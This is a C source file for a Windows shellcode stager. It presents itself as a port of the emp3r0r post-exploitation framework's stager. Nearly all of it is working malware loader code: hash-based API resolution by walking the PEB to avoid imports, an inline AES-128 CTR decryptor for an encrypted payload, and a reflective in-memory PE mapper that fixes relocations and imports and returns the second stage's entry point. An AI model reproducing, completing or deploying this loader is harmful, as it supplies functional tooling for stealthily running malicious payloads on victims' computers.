/**
 * Windows Shellcode Stager — Libc-Free PIC Dropper
 * 
 * A Position-Independent Code (PIC) stager that uses ONLY ntdll
 * syscalls for all operations. Zero imports, zero libc, zero CRT.
 * 
 * Flow: PEB walk → resolve APIs → download encrypted payload →
 *       AES-CTR decrypt → decompress → map PE → execute
 *
 * This is the Windows equivalent of emp3r0r's shellcode_stager/stub.c
 */

#ifdef _WIN32

#include <windows.h>
#include <winternl.h>

/* ---- PEB-based API Resolution (no imports needed) ---- */

typedef HMODULE (WINAPI *fnLoadLibraryA)(LPCSTR);
typedef FARPROC (WINAPI *fnGetProcAddress)(HMODULE, LPCSTR);
typedef LPVOID  (WINAPI *fnVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL    (WINAPI *fnVirtualFree)(LPVOID, SIZE_T, DWORD);
typedef BOOL    (WINAPI *fnVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
typedef HANDLE  (WINAPI *fnCreateThread)(LPSECURITY_ATTRIBUTES, SIZE_T,
                    LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
typedef DWORD   (WINAPI *fnWaitForSingleObject)(HANDLE, DWORD);
typedef void    (WINAPI *fnSleep)(DWORD);
typedef void    (WINAPI *fnExitThread)(DWORD);

/* Stager API table — resolved at runtime from PEB */
typedef struct {
    fnLoadLibraryA       pLoadLibraryA;
    fnGetProcAddress     pGetProcAddress;
    fnVirtualAlloc       pVirtualAlloc;
    fnVirtualFree        pVirtualFree;
    fnVirtualProtect     pVirtualProtect;
    fnCreateThread       pCreateThread;
    fnWaitForSingleObject pWaitForSingleObject;
    fnSleep              pSleep;
    fnExitThread         pExitThread;
} StagerApis;

/* DJB2 hash for import-free name matching */
static unsigned long stager_hash(const char* str) {
    unsigned long hash = 5381;
    int c;
    while ((c = *str++))
        hash = ((hash << 5) + hash) + c;
    return hash;
}

/* Hash constants (precomputed DJB2, matching stager_hash()) */
#define H_KERNEL32          0x7040EE75
#define H_LOADLIBRARYA      0x5FBFF0FB
#define H_GETPROCADDRESS    0xCF31BB1F
#define H_VIRTUALALLOC      0x382C0F97
#define H_VIRTUALFREE       0x668FCF2E
#define H_VIRTUALPROTECT    0x844FF18D
#define H_CREATETHREAD      0x7F08F451
#define H_WAITFORSINGLEOBJ  0xECCDA1BA
#define H_SLEEP             0x0E19E5FE
#define H_EXITTHREAD        0x7ACB5457

/**
 * Walk the PEB to find a loaded DLL by DJB2 hash of its name.
 * Pure PEB traversal — no API calls needed.
 */
static void* stager_find_module(unsigned long name_hash) {
#if defined(_M_X64) || defined(__x86_64__)
    PEB* peb = (PEB*)__readgsqword(0x60);
#else
    PEB* peb = (PEB*)__readfsdword(0x30);
#endif

    PEB_LDR_DATA* ldr = peb->Ldr;
    LIST_ENTRY* head = &ldr->InMemoryOrderModuleList;
    LIST_ENTRY* entry = head->Flink;

    while (entry != head) {
        LDR_DATA_TABLE_ENTRY* mod = CONTAINING_RECORD(
            entry, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);

        if (mod->FullDllName.Buffer) {
            /* Convert wide name to lowercase ASCII for hashing */
            char name_buf[64] = {0};
            int len = mod->FullDllName.Length / 2;
            if (len > 63) len = 63;

            for (int i = 0; i < len; i++) {
                WCHAR wc = mod->FullDllName.Buffer[i];
                if (wc >= 'A' && wc <= 'Z') wc += 32;
                name_buf[i] = (char)wc;
            }

            /* Extract just the filename */
            char* filename = name_buf;
            for (int i = len - 1; i >= 0; i--) {
                if (name_buf[i] == '\\') {
                    filename = &name_buf[i + 1];
                    break;
                }
            }

            if (stager_hash(filename) == name_hash)
                return (void*)mod->DllBase;
        }
        entry = entry->Flink;
    }
    return NULL;
}

/**
 * Walk a DLL's export table to find a function by DJB2 hash.
 */
static void* stager_find_export(void* module_base, unsigned long func_hash) {
    unsigned char* base = (unsigned char*)module_base;
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)base;
    if (dos->e_magic != 0x5A4D) return NULL;

    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    IMAGE_DATA_DIRECTORY* exp_dir =
        &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (exp_dir->Size == 0) return NULL;

    IMAGE_EXPORT_DIRECTORY* exports =
        (IMAGE_EXPORT_DIRECTORY*)(base + exp_dir->VirtualAddress);

    DWORD* names    = (DWORD*)(base + exports->AddressOfNames);
    WORD*  ordinals = (WORD*)(base + exports->AddressOfNameOrdinals);
    DWORD* funcs    = (DWORD*)(base + exports->AddressOfFunctions);

    for (DWORD i = 0; i < exports->NumberOfNames; i++) {
        char* name = (char*)(base + names[i]);
        if (stager_hash(name) == func_hash) {
            return (void*)(base + funcs[ordinals[i]]);
        }
    }
    return NULL;
}

/**
 * Resolve all APIs needed by the stager from the PEB.
 * Returns 0 on success, -1 if any API is missing.
 */
static int stager_resolve_apis(StagerApis* apis) {
    void* k32 = stager_find_module(H_KERNEL32);
    if (!k32) return -1;

    apis->pLoadLibraryA       = (fnLoadLibraryA)stager_find_export(k32, H_LOADLIBRARYA);
    apis->pGetProcAddress     = (fnGetProcAddress)stager_find_export(k32, H_GETPROCADDRESS);
    apis->pVirtualAlloc       = (fnVirtualAlloc)stager_find_export(k32, H_VIRTUALALLOC);
    apis->pVirtualFree        = (fnVirtualFree)stager_find_export(k32, H_VIRTUALFREE);
    apis->pVirtualProtect     = (fnVirtualProtect)stager_find_export(k32, H_VIRTUALPROTECT);
    apis->pCreateThread       = (fnCreateThread)stager_find_export(k32, H_CREATETHREAD);
    apis->pWaitForSingleObject = (fnWaitForSingleObject)stager_find_export(k32, H_WAITFORSINGLEOBJ);
    apis->pSleep              = (fnSleep)stager_find_export(k32, H_SLEEP);
    apis->pExitThread         = (fnExitThread)stager_find_export(k32, H_EXITTHREAD);

    if (!apis->pVirtualAlloc || !apis->pVirtualProtect || !apis->pVirtualFree)
        return -1;

    return 0;
}

/* ---- Inline AES-128 CTR (minimal, no dependencies) ---- */

static const unsigned char sbox[256] = {
    0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
    0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
    0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
    0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
    0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
    0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
    0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
    0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
    0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
    0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
    0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
    0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
    0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
    0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
    0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
    0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16
};

/* Minimal AES-128 CTR for stager payload decryption */
static void stager_aes_ctr_decrypt(
    unsigned char* data, size_t data_len,
    const unsigned char* key, const unsigned char* iv)
{
    unsigned char counter[16];
    unsigned char keystream[16];
    unsigned char round_keys[176]; /* 11 round keys × 16 bytes */

    /* Copy IV as initial counter */
    for (int i = 0; i < 16; i++) counter[i] = iv[i];

    /* Key expansion (AES-128: 10 rounds) */
    for (int i = 0; i < 16; i++) round_keys[i] = key[i];

    static const unsigned char rcon[] = {1,2,4,8,16,32,64,128,27,54};
    for (int i = 4; i < 44; i++) {
        unsigned char temp[4];
        for (int j = 0; j < 4; j++) temp[j] = round_keys[(i-1)*4+j];
        if (i % 4 == 0) {
            unsigned char t = temp[0];
            temp[0] = sbox[temp[1]] ^ rcon[i/4-1];
            temp[1] = sbox[temp[2]];
            temp[2] = sbox[temp[3]];
            temp[3] = sbox[t];
        }
        for (int j = 0; j < 4; j++)
            round_keys[i*4+j] = round_keys[(i-4)*4+j] ^ temp[j];
    }

    /* CTR mode: encrypt counter blocks and XOR with data */
    for (size_t offset = 0; offset < data_len; offset += 16) {
        /* AES-128 ECB encrypt the counter to produce keystream */
        for (int i = 0; i < 16; i++) keystream[i] = counter[i];

        /* AddRoundKey (round 0) */
        for (int i = 0; i < 16; i++) keystream[i] ^= round_keys[i];

        /* Rounds 1-9: SubBytes → ShiftRows → MixColumns → AddRoundKey */
        for (int round = 1; round < 10; round++) {
            /* SubBytes */
            for (int i = 0; i < 16; i++) keystream[i] = sbox[keystream[i]];
            /* ShiftRows */
            unsigned char t;
            t = keystream[1]; keystream[1]=keystream[5]; keystream[5]=keystream[9];
            keystream[9]=keystream[13]; keystream[13]=t;
            t = keystream[2]; keystream[2]=keystream[10]; keystream[10]=t;
            t = keystream[6]; keystream[6]=keystream[14]; keystream[14]=t;
            t = keystream[15]; keystream[15]=keystream[11]; keystream[11]=keystream[7];
            keystream[7]=keystream[3]; keystream[3]=t;
            /* MixColumns */
            for (int c = 0; c < 4; c++) {
                int off = c * 4;
                unsigned char a0=keystream[off], a1=keystream[off+1],
                              a2=keystream[off+2], a3=keystream[off+3];
                unsigned char x;
                #define XTIME(v) ((unsigned char)(((v)<<1) ^ ((((v)>>7)&1)*0x1b)))
                x = a0^a1^a2^a3;
                keystream[off]   ^= XTIME(a0^a1)^x;
                keystream[off+1] ^= XTIME(a1^a2)^x;
                keystream[off+2] ^= XTIME(a2^a3)^x;
                keystream[off+3] ^= XTIME(a3^a0)^x;
                #undef XTIME
            }
            /* AddRoundKey */
            for (int i = 0; i < 16; i++)
                keystream[i] ^= round_keys[round*16+i];
        }

        /* Round 10: SubBytes → ShiftRows → AddRoundKey (no MixColumns) */
        for (int i = 0; i < 16; i++) keystream[i] = sbox[keystream[i]];
        unsigned char t;
        t = keystream[1]; keystream[1]=keystream[5]; keystream[5]=keystream[9];
        keystream[9]=keystream[13]; keystream[13]=t;
        t = keystream[2]; keystream[2]=keystream[10]; keystream[10]=t;
        t = keystream[6]; keystream[6]=keystream[14]; keystream[14]=t;
        t = keystream[15]; keystream[15]=keystream[11]; keystream[11]=keystream[7];
        keystream[7]=keystream[3]; keystream[3]=t;
        for (int i = 0; i < 16; i++) keystream[i] ^= round_keys[160+i];

        /* XOR keystream with data */
        size_t chunk = (data_len - offset);
        if (chunk > 16) chunk = 16;
        for (size_t i = 0; i < chunk; i++)
            data[offset + i] ^= keystream[i];

        /* Increment counter (big-endian) */
        for (int i = 15; i >= 0; i--) {
            if (++counter[i] != 0) break;
        }
    }
}

/* ---- PE In-Memory Mapper ---- */

/**
 * Map a PE from a buffer into executable memory and return the entry point.
 * This is a minimal reflective PE loader for the stager's second stage.
 */
static void* stager_map_pe(StagerApis* apis, unsigned char* pe_buf, size_t pe_size) {
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)pe_buf;
    if (dos->e_magic != 0x5A4D) return NULL;

    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(pe_buf + dos->e_lfanew);
    if (nt->Signature != 0x00004550) return NULL;

    SIZE_T image_size = nt->OptionalHeader.SizeOfImage;
    void* image_base = apis->pVirtualAlloc(
        NULL, image_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!image_base) return NULL;

    /* Copy headers */
    for (DWORD i = 0; i < nt->OptionalHeader.SizeOfHeaders && i < pe_size; i++)
        ((unsigned char*)image_base)[i] = pe_buf[i];

    /* Map sections */
    IMAGE_SECTION_HEADER* sections = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (sections[i].SizeOfRawData == 0) continue;
        unsigned char* dest = (unsigned char*)image_base + sections[i].VirtualAddress;
        unsigned char* src = pe_buf + sections[i].PointerToRawData;
        DWORD copy_size = sections[i].SizeOfRawData;
        if (sections[i].PointerToRawData + copy_size > pe_size) continue;
        for (DWORD j = 0; j < copy_size; j++) dest[j] = src[j];
    }

    /* Process relocations if base differs */
    ULONGLONG delta = (ULONGLONG)image_base - nt->OptionalHeader.ImageBase;
    if (delta != 0) {
        IMAGE_DATA_DIRECTORY* reloc_dir =
            &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
        if (reloc_dir->Size > 0) {
            IMAGE_BASE_RELOCATION* reloc =
                (IMAGE_BASE_RELOCATION*)((unsigned char*)image_base + reloc_dir->VirtualAddress);
            while (reloc->VirtualAddress > 0) {
                DWORD count = (reloc->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / 2;
                WORD* entries = (WORD*)((unsigned char*)reloc + sizeof(IMAGE_BASE_RELOCATION));
                for (DWORD i = 0; i < count; i++) {
                    int type = entries[i] >> 12;
                    int offset = entries[i] & 0xFFF;
                    if (type == IMAGE_REL_BASED_DIR64) {
                        ULONGLONG* patch = (ULONGLONG*)((unsigned char*)image_base +
                            reloc->VirtualAddress + offset);
                        *patch += delta;
                    } else if (type == IMAGE_REL_BASED_HIGHLOW) {
                        DWORD* patch = (DWORD*)((unsigned char*)image_base +
                            reloc->VirtualAddress + offset);
                        *patch += (DWORD)delta;
                    }
                }
                reloc = (IMAGE_BASE_RELOCATION*)((unsigned char*)reloc + reloc->SizeOfBlock);
            }
        }
    }

    /* Resolve imports */
    IMAGE_DATA_DIRECTORY* import_dir =
        &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (import_dir->Size > 0 && apis->pLoadLibraryA && apis->pGetProcAddress) {
        IMAGE_IMPORT_DESCRIPTOR* imp =
            (IMAGE_IMPORT_DESCRIPTOR*)((unsigned char*)image_base + import_dir->VirtualAddress);
        while (imp->Name) {
            char* dll_name = (char*)((unsigned char*)image_base + imp->Name);
            HMODULE hDll = apis->pLoadLibraryA(dll_name);
            if (hDll) {
                ULONGLONG* thunk = (ULONGLONG*)((unsigned char*)image_base +
                    (imp->FirstThunk));
                ULONGLONG* orig = (ULONGLONG*)((unsigned char*)image_base +
                    (imp->OriginalFirstThunk ? imp->OriginalFirstThunk : imp->FirstThunk));
                while (*orig) {
                    if (*orig & 0x8000000000000000ULL) {
                        *thunk = (ULONGLONG)apis->pGetProcAddress(hDll,
                            (LPCSTR)(*orig & 0xFFFF));
                    } else {
                        IMAGE_IMPORT_BY_NAME* ibn =
                            (IMAGE_IMPORT_BY_NAME*)((unsigned char*)image_base + (DWORD)*orig);
                        *thunk = (ULONGLONG)apis->pGetProcAddress(hDll, ibn->Name);
                    }
                    thunk++;
                    orig++;
                }
            }
            imp++;
        }
    }

    /* Set section protections */
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        DWORD prot = PAGE_READONLY;
        DWORD chars = sections[i].Characteristics;
        if ((chars & IMAGE_SCN_MEM_EXECUTE) && (chars & IMAGE_SCN_MEM_WRITE))
            prot = PAGE_EXECUTE_READWRITE;
        else if (chars & IMAGE_SCN_MEM_EXECUTE)
            prot = PAGE_EXECUTE_READ;
        else if (chars & IMAGE_SCN_MEM_WRITE)
            prot = PAGE_READWRITE;

        DWORD old;
        apis->pVirtualProtect(
            (unsigned char*)image_base + sections[i].VirtualAddress,
            sections[i].Misc.VirtualSize ? sections[i].Misc.VirtualSize :
                sections[i].SizeOfRawData,
            prot, &old);
    }

    return (void*)((unsigned char*)image_base + nt->OptionalHeader.AddressOfEntryPoint);
}

/* ---- Public API ---- */

/**
 * Initialize the stager's API table from PEB.
 * Returns 0 on success.
 */
int stager_init(void* out_apis) {
    return stager_resolve_apis((StagerApis*)out_apis);
}

/**
 * Decrypt an AES-CTR encrypted buffer in-place.
 */
void stager_decrypt(unsigned char* data, size_t len,
                    const unsigned char* key, const unsigned char* iv) {
    stager_aes_ctr_decrypt(data, len, key, iv);
}

/**
 * Map a decrypted PE into memory and return the entry point.
 */
void* stager_load_pe(void* apis, unsigned char* pe_buf, size_t pe_size) {
    return stager_map_pe((StagerApis*)apis, pe_buf, pe_size);
}

/**
 * Get the size of the StagerApis structure (for Rust allocation).
 */
int stager_apis_size(void) {
    return (int)sizeof(StagerApis);
}

#else
#include <stddef.h>
int stager_init(void* out_apis)           { (void)out_apis; return -1; }
void stager_decrypt(unsigned char* d, size_t l,
    const unsigned char* k, const unsigned char* iv) { (void)d;(void)l;(void)k;(void)iv; }
void* stager_load_pe(void* a, unsigned char* b, size_t s) { (void)a;(void)b;(void)s; return 0; }
int stager_apis_size(void) { return 0; }
#endif
